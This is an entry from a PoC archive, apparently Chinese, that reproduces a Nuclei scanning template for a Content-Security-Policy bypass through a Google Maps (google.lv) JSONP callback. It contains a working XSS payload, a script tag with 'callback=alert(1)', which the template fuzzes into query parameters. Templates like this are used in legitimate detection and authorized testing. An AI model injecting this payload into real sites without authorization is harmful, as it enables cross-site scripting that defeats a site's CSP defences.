---
title: 'google-maps-lv-csp-bypass: Content-Security-Policy Bypass - Google Maps LV'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Google Maps LV
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/google-maps-lv-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/QCiMPDWvccgMvhXqU8LuHnr6xTw0mjwF0r13TC5LPP6waNtcgSI-BNnRdW3-2ymdAS36e40ODJCwn5oHdmVUezdXdEQDshnWfyW1DV9io2i3Aj2trh1yUQnMmA
references:
- https://pentest-tools.com/vulnerabilities-exploits/content-security-policy-bypass-via-google-maps-de_26648
- https://security.stackexchange.com/questions/138203/how-does-a-trusted-maps-googleapis-com-in-csp-enable-an-xss-vulnerability-json
- https://s4e.io/tools/google-maps-content-security-policy-bypass-scanner
- https://developers.google.com/maps/documentation/javascript/content-security-policy
- https://content-security-policy.com/examples/google-maps/
- https://www.blackhillsinfosec.com/jsonpeek-and-csp-b-gone/
- https://github.com/google/csp-evaluator/blob/master/allowlist_bypasses/json/jsonp.json
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://joaxcar.com/blog/2024/02/19/csp-bypass-on-portswigger-net-using-google-script-resources/
- https://labs.detectify.com/how-to/using-google-analytics-for-data-extraction/
---

# google-maps-lv-csp-bypass: Content-Security-Policy Bypass - Google Maps LV

> 数据来源：[BiuPoC](https://poc.biu.life/ti/QCiMPDWvccgMvhXqU8LuHnr6xTw0mjwF0r13TC5LPP6waNtcgSI-BNnRdW3-2ymdAS36e40ODJCwn5oHdmVUezdXdEQDshnWfyW1DV9io2i3Aj2trh1yUQnMmA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Google Maps LV
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: google-maps-lv-csp-bypass

info:
  name: Content-Security-Policy Bypass - Google Maps LV
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,google-maps-lv,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "google.lv"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: google_maps_lv_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://maps.google.lv/maps/api/js?sensor=false&callback=alert(1)"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "google_maps_lv_csp_xss == true"
# digest: 4a0a00473045022100f734360572b96cd1563cf1739a09334b1f699b38011f84dfe423e0e0411a54b40220733058bc4956918929752f63b09218c4acb1170912a7a0711f8a952b1f2985be:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_google-maps-lv-csp-bypass-content-security-policy-bypass-google-maps-lv.yaml`](../../pocs/2025/2025_google-maps-lv-csp-bypass-content-security-policy-bypass-google-maps-lv.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/google-maps-lv-csp-bypass.yaml
- https://pentest-tools.com/vulnerabilities-exploits/content-security-policy-bypass-via-google-maps-de_26648
- https://security.stackexchange.com/questions/138203/how-does-a-trusted-maps-googleapis-com-in-csp-enable-an-xss-vulnerability-json
- https://s4e.io/tools/google-maps-content-security-policy-bypass-scanner
- https://developers.google.com/maps/documentation/javascript/content-security-policy
- https://content-security-policy.com/examples/google-maps/
- https://www.blackhillsinfosec.com/jsonpeek-and-csp-b-gone/
- https://github.com/google/csp-evaluator/blob/master/allowlist_bypasses/json/jsonp.json
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://joaxcar.com/blog/2024/02/19/csp-bypass-on-portswigger-net-using-google-script-resources/
- https://labs.detectify.com/how-to/using-google-analytics-for-data-extraction/
